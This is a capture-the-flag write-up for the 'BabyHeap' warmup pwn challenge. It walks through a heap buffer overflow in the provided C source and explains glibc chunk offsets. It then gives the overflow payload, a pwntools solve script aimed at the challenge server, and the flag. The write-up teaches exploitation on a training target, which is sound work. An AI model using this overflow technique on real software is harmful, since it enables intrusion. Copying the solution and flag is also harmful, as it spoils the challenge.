# BabyHeap — Warmup (pwn)

BabyHeap is a pwn warmup challenge (id 79, dynamic) by author t4k1, served at `nc warmup-baby-heap.challenges.bsides.shellmates.club 12003`. The `dist.zip` archive provides `main.c`, a `Dockerfile` and the binary `chall`. The statement is a single sentence: "Write a short bio. Only admin gets the flag." The final flag is `shellmates{h34p_chunks_l1v3_n3xt_d00r_t00}`.

## A bio that overflows into the neighboring account

The program allocates a buffer for a bio (`bio`), then an account (`acc`) initialized to `"guest"`. It reads our bio, prints the account name and hands out the flag if that name equals `"admin"`. The provided source code is:

```c
struct account {
    char user[16];
};

static void win(void) {
    char buf[128];
    int fd = open("flag.txt", O_RDONLY);
    ssize_t n = read(fd, buf, sizeof(buf));
    if (n > 0) write(1, buf, n);
    _exit(0);
}

int main(void) {
    ...
    char *bio = malloc(0x20);
    struct account *acc = malloc(sizeof(struct account));
    strcpy(acc->user, "guest");

    printf("Bio: ");
    read(0, bio, 0x100);

    printf("Logged in as: %s\n", acc->user);
    if (strcmp(acc->user, "admin") == 0)
        win();
    puts("Admins only.");
    return 0;
}
```

The bug is classic: `bio` is 32 bytes (`malloc(0x20)`) but `read` reads `0x100` bytes. This is a **heap buffer overflow**. Both allocations happen back to back with no free in between: on the heap, the two chunks are adjacent. By overflowing `bio`, we reach the contents of `acc->user`.

![Ghidra — decompilation of main() for BabyHeap](img/bsides/ghidra-babyheap.png)

*Ghidra screenshot: `main()` reads a bio then checks `acc->user` to call `win()`.*

## Why the offset is 0x30 and not 0x20

You must not reason solely with the size requested from `malloc`. On glibc x86-64 (here Ubuntu 24.04, glibc 2.39):

- `malloc(0x20)` reserves a chunk of size `0x30`, including the `0x10`-byte header, aligned on 16 bytes;
- `malloc(sizeof(struct account))` = `malloc(0x10)` reserves a chunk of size `0x20`.

The user area of `bio` starts at `chunk_bio + 0x10`. The next chunk (`acc`) starts at `chunk_bio + 0x30`, and its user area at `chunk_bio + 0x40`. So there are **0x30 bytes between `bio` and `acc->user`**. We can check this empirically locally with a fake `flag.txt`, trying several offsets:

| Offset before `"admin"` | Displayed result | Interpretation |
|---|---|---|
| `0x20` | `guest` | does not reach `acc` |
| `0x28` | `guest` | does not reach `acc->user` |
| `0x30` | `admin` then flag | correct offset |
| `0x38` | `AAAAAAAAadmin` | wrote in the middle of `acc->user` |

At offset `0x30`, we also overwrite the header of the `acc` chunk (between `bio` and `acc->user`) with `A`s. That is harmless here: after the overflow, the program performs no further `malloc`/`free`; it simply reads `acc->user` through `strcmp` and `printf`.

## Writing "admin" into the neighboring chunk

The payload is therefore `b"A" * 0x30 + b"admin\x00"`. The trailing `\x00` matters: `strcmp` compares NUL-terminated strings. If we send a newline or extra bytes after `"admin"`, the string no longer equals exactly `"admin"`. With this payload the program prints `Logged in as: admin`, the comparison succeeds and `win()` dumps `flag.txt` to stdout:

```text
Logged in as: admin
shellmates{h34p_chunks_l1v3_n3xt_d00r_t00}
```

## The complete script

The solving script, `challenges/warmup/babyheap/solve.py`, supports a local mode with the `local` argument and otherwise connects to the remote service. It waits for the `Bio: ` prompt, sends the payload and collects the full output before extracting the flag in the `shellmates{...}` format:

```python
#!/usr/bin/env python3
from pwn import *
import sys, os, re
os.chdir(os.path.dirname(os.path.abspath(__file__)))

context.log_level = 'info'

HOST = "warmup-baby-heap.challenges.bsides.shellmates.club"
PORT = 12003

def main():
    if len(sys.argv) > 1 and sys.argv[1] == "local":
        p = process("./chall")
    else:
        p = remote(HOST, PORT)
    # bio = malloc(0x20) puis acc = malloc(0x10), adjacents.
    # read(0, bio, 0x100) déborde sur acc : offset 0x30 jusqu'à acc->user.
    p.recvuntil(b"Bio: ")
    p.send(b"A" * 0x30 + b"admin\x00")
    out = p.recvall(timeout=5)
    print(out.decode(errors="replace"))
    m = re.search(rb"shellmates\{[^}]+\}", out)
    if m:
        print("FLAG:", m.group().decode())

if __name__ == "__main__":
    main()
```

## The flag

```text
shellmates{h34p_chunks_l1v3_n3xt_d00r_t00}
```
